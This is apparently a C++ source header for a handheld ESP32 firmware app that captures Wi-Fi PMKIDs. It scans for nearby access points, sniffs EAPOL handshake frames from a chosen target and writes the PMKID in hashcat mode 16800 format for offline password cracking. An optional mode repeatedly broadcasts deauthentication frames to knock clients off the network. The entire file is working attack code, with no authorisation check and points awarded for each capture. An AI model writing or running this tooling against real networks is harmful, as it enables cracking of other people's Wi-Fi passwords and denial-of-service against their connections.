// =============================================================================
//  PmkidApp.h  -  PMKID capture (hashcat mode 16800, no connected client
//     needed on your side). Picks a target AP, listens for EAPOL message 1
//     of the 4-way handshake (sent the instant ANY client associates) and
//     pulls the PMKID straight out of it when the AP includes one.
//     Appends "PMKID*AP*STA*ESSID(hex)" lines to /pmkid.log ->
//       hashcat -m 16800 pmkid.log wordlist.txt
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "core/Storage.h"
#include "WifiCommon.h"
extern "C" {
  #include "esp_wifi.h"
}

class PmkidApp : public App {
public:
    PmkidApp() { title = "PMKID"; _self = this; }

    void onEnter() override { if (_mode == PICK && _n < 0) doScan(); }
    void onExit()  override {
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        WifiCtl::stop();
    }

    App* tick(Btn b) override {
        if (_mode == PICK) {
            switch (b) {
                case Btn::Back:   return BACK;
                case Btn::Next:   if (_n > 0) { _sel = (_sel+1)%_n; markDirty(); } return nullptr;
                case Btn::Alt:    doScan(); return nullptr;
                case Btn::Select: if (_n > 0) beginCapture(); return nullptr;
                default: return nullptr;
            }
        }
        // CAPTURE
        if (b == Btn::Back) {
            esp_wifi_set_promiscuous_rx_cb(nullptr);
            WifiCtl::stop(); _mode = PICK; markDirty(); return nullptr;
        }
        if (b == Btn::Select || b == Btn::Alt) { _kick = !_kick; markDirty(); }
        uint32_t now = millis();
        if (_kick && now - _tKick >= 300) {        // nudge clients to reassociate
            _tKick = now;
            static const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
            uint8_t f[26];
            int len = WifiCtl::buildDeauth(f, _ap[_sel].bssid, bcast, 7);
            WifiCtl::send(f, len);
        }
        if (_found != _shown) { _shown = _found; markDirty(); }
        return nullptr;
    }

    void draw() override {
        if (_mode == PICK) { drawPick(); return; }
        const Palette& p = theme();
        UI::clear();
        char hdr[24]; snprintf(hdr, sizeof(hdr), "PMKID ch%d", _ap[_sel].channel);
        UI::header(hdr);
        M5.Display.setFont(&fonts::Font0);
        M5.Display.setTextDatum(middle_center);
        bool got = (millis() - _lastHit) < 2500 && _found > 0;
        M5.Display.setTextSize(2);
        M5.Display.setTextColor(got ? (p.good==p.bg?p.text:p.good) : p.text, p.bg);
        M5.Display.drawString(got ? "GOT ONE!" : "listening", SCREEN_W/2, UI::bodyTop()+22);
        M5.Display.setTextSize(1);
        M5.Display.setTextColor(p.textDim, p.bg);
        M5.Display.drawString(_ap[_sel].ssid, SCREEN_W/2, UI::bodyTop()+44);
        M5.Display.setTextColor(p.text, p.bg);
        char s[32]; snprintf(s, sizeof(s), "captured: %lu", (unsigned long)_found);
        M5.Display.drawString(s, SCREEN_W/2, UI::bodyTop()+60);
        UI::footer(nullptr, _kick ? "Kick:ON" : "Kick:OFF", "Back");
    }

private:
    void drawPick() {
        char hdr[22]; snprintf(hdr, sizeof(hdr), "PMKID (%d)", _n < 0 ? 0 : _n);
        UI::header(hdr);
        UI::listIco(_n < 0 ? 0 : _n, _sel, [this](int i){
            static char r[40];
            snprintf(r, sizeof(r), "%.14s c%d", _ap[i].ssid, _ap[i].channel);
            return (const char*)r;
        }, [](int){ return Ico::Skull; });
        UI::footer("Next", "Target", "Rescan");
    }

    void doScan() {
        UI::banner("Scanning", "looking for APs...");
        _n = WifiCtl::scan(_ap, MAX_SCAN_RESULTS);
        _sel = 0; markDirty();
    }

    void beginCapture() {
        _mode = CAPTURE; _kick = false; _tKick = millis();
        _found = 0; _shown = 0; _lastHit = 0;
        WifiCtl::beginRaw(_ap[_sel].channel);
        esp_wifi_set_promiscuous_rx_cb(&cb);
        markDirty();
    }

    static void cb(void* buf, wifi_promiscuous_pkt_type_t type) {
        if (!_self || type != WIFI_PKT_DATA) return;
        auto* pkt = (wifi_promiscuous_pkt_t*)buf;
        int sig = pkt->rx_ctrl.sig_len;
        const uint8_t* pl = pkt->payload;
        if (sig < 24) return;
        uint8_t fc = pl[0];
        if (((fc >> 2) & 3) != 2) return;              // data frame
        int hdr = 24;
        if ((fc >> 4) & 0x08) hdr += 2;                 // QoS
        if (sig < hdr + 8 + 99) return;
        if (pl[hdr]!=0xAA || pl[hdr+1]!=0xAA || pl[hdr+6]!=0x88 || pl[hdr+7]!=0x8E) return;

        const uint8_t* ap = _self->_ap[_self->_sel].bssid;
        if (memcmp(pl + 16, ap, 6) != 0) return;        // not our target BSSID

        const uint8_t* eap = pl + hdr + 8;
        uint16_t keyInfo = ((uint16_t)eap[5] << 8) | eap[6];
        bool install = keyInfo & 0x0040, ack = keyInfo & 0x0080, mic = keyInfo & 0x0100;
        if (install || !ack || mic) return;             // only EAPOL message 1

        int keyDataLen = ((int)eap[97] << 8) | eap[98];
        if (keyDataLen <= 0 || keyDataLen > 200) return;
        if (sig < hdr + 8 + 99 + keyDataLen) return;
        const uint8_t* kd = eap + 99;

        int i = 0;
        while (i + 2 <= keyDataLen) {
            uint8_t tag = kd[i], len = kd[i+1];
            if (i + 2 + len > keyDataLen) break;
            if (tag == 0xDD && len >= 20 &&
                kd[i+2]==0x00 && kd[i+3]==0x0F && kd[i+4]==0xAC && kd[i+5]==0x04) {
                const uint8_t* pmkid = kd + i + 6;       // 16 bytes
                const uint8_t* sta   = pl + 10;          // addr2 = client
                _self->logHit(pmkid, ap, sta);
                return;
            }
            i += 2 + len;
        }
    }

    void logHit(const uint8_t* pmkid, const uint8_t* ap, const uint8_t* sta) {
        char line[160]; int p = 0;
        for (int i = 0; i < 16; ++i) p += snprintf(line+p, sizeof(line)-p, "%02x", pmkid[i]);
        line[p++] = '*';
        for (int i = 0; i < 6; ++i)  p += snprintf(line+p, sizeof(line)-p, "%02x", ap[i]);
        line[p++] = '*';
        for (int i = 0; i < 6; ++i)  p += snprintf(line+p, sizeof(line)-p, "%02x", sta[i]);
        line[p++] = '*';
        const char* ssid = _ap[_sel].ssid;
        for (size_t i = 0; i < strlen(ssid); ++i)
            p += snprintf(line+p, sizeof(line)-p, "%02x", (uint8_t)ssid[i]);
        line[p] = 0;
        Storage::appendLine("/pmkid.log", line);
        settings.addXp(15);
        _found++; _lastHit = millis();
    }

    enum Mode { PICK, CAPTURE };
    inline static PmkidApp* _self = nullptr;
    ApInfo _ap[MAX_SCAN_RESULTS];
    int    _n = -1, _sel = 0;
    Mode   _mode = PICK;
    bool   _kick = false;
    volatile uint32_t _found = 0;
    uint32_t _shown = 0, _lastHit = 0, _tKick = 0;
};
